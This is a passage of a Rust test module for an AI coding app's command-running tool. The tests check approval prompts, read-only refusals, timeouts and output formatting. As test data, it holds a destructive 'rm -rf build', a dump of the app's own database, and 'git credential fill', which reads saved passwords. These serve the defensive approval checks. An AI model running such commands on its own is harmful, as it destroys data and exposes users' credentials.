            let mut read_only = fixture(ToolModeProfile::Code, true);
            read_only.ctx.read_only = true;
            let chat = fixture(ToolModeProfile::Chat, true);
            for (f, why) in [
                (&read_only, "read-only session"),
                (&chat, "only in a Code session"),
            ] {
                let out = run(f, json!({ "command": "npm run dev", "background": true })).await;
                assert!(out.is_error && out.content.contains(why), "{}", out.content);
                assert!(f.host.started.lock().unwrap().is_empty());
                assert!(
                    f.approver.asked.lock().unwrap().is_empty(),
                    "refused before asking"
                );
            }
        }

        #[tokio::test]
        async fn an_ordinary_command_in_a_project_runs_without_asking() {
            let f = fixture(ToolModeProfile::Code, false);
            let out = run(&f, json!({ "command": "cargo test" })).await;
            assert_eq!(out.content, "Exit code: 0 (5ms)\nok");
            assert!(!out.is_error);
            assert!(f.approver.asked.lock().unwrap().is_empty());
            // The default timeout, since neither the call nor Settings named one.
            assert_eq!(
                *f.host.ran.lock().unwrap(),
                [("cargo test".to_string(), 30)]
            );
        }

        #[tokio::test]
        async fn the_timeout_comes_from_the_call_then_settings() {
            let f = fixture(ToolModeProfile::Code, false);
            save(&f, "codeRunCommandTimeoutSecs", json!(90));
            run(&f, json!({ "command": "make" })).await;
            run(&f, json!({ "command": "make", "timeout_secs": 600 })).await;
            let ran = f.host.ran.lock().unwrap();
            assert_eq!(ran[0].1, 90);
            assert_eq!(ran[1].1, 600);
        }

        #[tokio::test]
        async fn a_destructive_command_is_asked_about_and_a_no_stops_it() {
            let f = fixture(ToolModeProfile::Code, false);
            let out = run(&f, json!({ "command": "rm -rf build" })).await;
            assert!(out.is_error);
            assert!(out.content.starts_with("Command denied by the user"));
            assert!(f.host.ran.lock().unwrap().is_empty());
            let asked = f.approver.asked.lock().unwrap();
            assert_eq!(asked[0]["command"], "rm -rf build");
            assert_eq!(
                asked[0]["reasons"],
                json!(["looks destructive or hard to undo"])
            );
        }

        #[tokio::test]
        async fn run_without_asking_covers_the_project_and_not_the_apps_own_data() {
            let f = fixture(ToolModeProfile::Code, true);
            save(&f, "codeAutoApprove", json!(true));
            run(&f, json!({ "command": "rm -rf build" })).await;
            assert!(f.approver.asked.lock().unwrap().is_empty());

            run(
                &f,
                json!({ "command": "sqlite3 /app/data/haruspex.db .dump" }),
            )
            .await;
            {
                let asked = f.approver.asked.lock().unwrap();
                assert_eq!(asked.len(), 1);
                assert_eq!(
                    asked[0]["reasons"],
                    json!(["touches Haruspex's data directory"])
                );
            }

            // Nor does it cover the passwords git has saved.
            run(&f, json!({ "command": "echo url=x | git credential fill" })).await;
            let asked = f.approver.asked.lock().unwrap();
            assert_eq!(asked.len(), 2);
            assert_eq!(asked[1]["alwaysAsk"], true);
        }

        #[tokio::test]
        async fn a_turn_that_only_reads_is_asked_about_every_command() {
            let mut f = fixture(ToolModeProfile::Code, true);
            f.ctx.read_only = true;
            // "Run without asking" does not cover it.
            save(&f, "codeAutoApprove", json!(true));
            let out = run(&f, json!({ "command": "ls" })).await;
            assert!(!out.is_error, "{}", out.content);
            let asked = f.approver.asked.lock().unwrap();
            assert_eq!(asked.len(), 1);
            assert_eq!(asked[0]["alwaysAsk"], true);
            assert_eq!(
                asked[0]["reasons"],
                json!(["this session only reads, so every command it runs is checked with you"])
            );
        }

        #[tokio::test]
        async fn outside_a_project_and_a_terminal_every_command_is_asked_about() {
            let f = fixture(ToolModeProfile::Shell, true);
            run(&f, json!({ "command": "ls" })).await;
            assert_eq!(f.approver.asked.lock().unwrap().len(), 1);
        }

        #[tokio::test]
        async fn a_command_needs_a_folder_to_run_in() {
            let mut f = fixture(ToolModeProfile::Code, true);
            f.ctx.workdir = None;
            let out = run(&f, json!({ "command": "ls" })).await;
            assert_eq!(out.content, "Error: No working directory set.");
            assert!(f.host.ran.lock().unwrap().is_empty());
        }

        #[test]
        fn a_finished_command_reads_exit_code_first_with_stderr_labelled() {
            let redactor = crate::secrets::SecretRedactor::new();
            let failed = format_outcome(
                &CommandOutcome {
                    stdout: "building\n".into(),
                    stderr: "error: nope\n".into(),
                    exit_code: Some(2),
                    duration_ms: 12,
                    ..CommandOutcome::default()
                },
                &redactor,
            );
            assert!(failed.is_error);
            assert_eq!(
                failed.content,
                "Exit code: 2 (12ms)\nbuilding\n[stderr]\nerror: nope"
            );

            let silent = format_outcome(
                &CommandOutcome {
                    exit_code: Some(0),
                    duration_ms: 3,
                    ..CommandOutcome::default()
                },
                &redactor,
            );
            assert_eq!(
                silent.content,
                "Exit code: 0 (3ms) — command succeeded with no output."
            );

            let killed = format_outcome(
                &CommandOutcome {
                    killed: true,
                    duration_ms: 30_000,
                    ..CommandOutcome::default()
                },
                &redactor,
            );
            assert!(killed.is_error);
            assert!(killed
                .content
                .starts_with("Command killed (timeout or cancellation)"));

            // #1908: the work finished; only what it left in the background
            // was stopped. Still a success, and the output is there.
            let held = format_outcome(
                &CommandOutcome {
                    stdout: "rendered 48 frames\n".into(),
                    exit_code: Some(0),
                    duration_ms: 2_010,
                    stopped_background: true,
                    ..CommandOutcome::default()
                },
                &redactor,
            );
            assert!(!held.is_error);
            assert_eq!(
                held.content,
                format!("Exit code: 0 (2010ms) {STOPPED_BACKGROUND_NOTE}\nrendered 48 frames")
            );
        }
    }
}
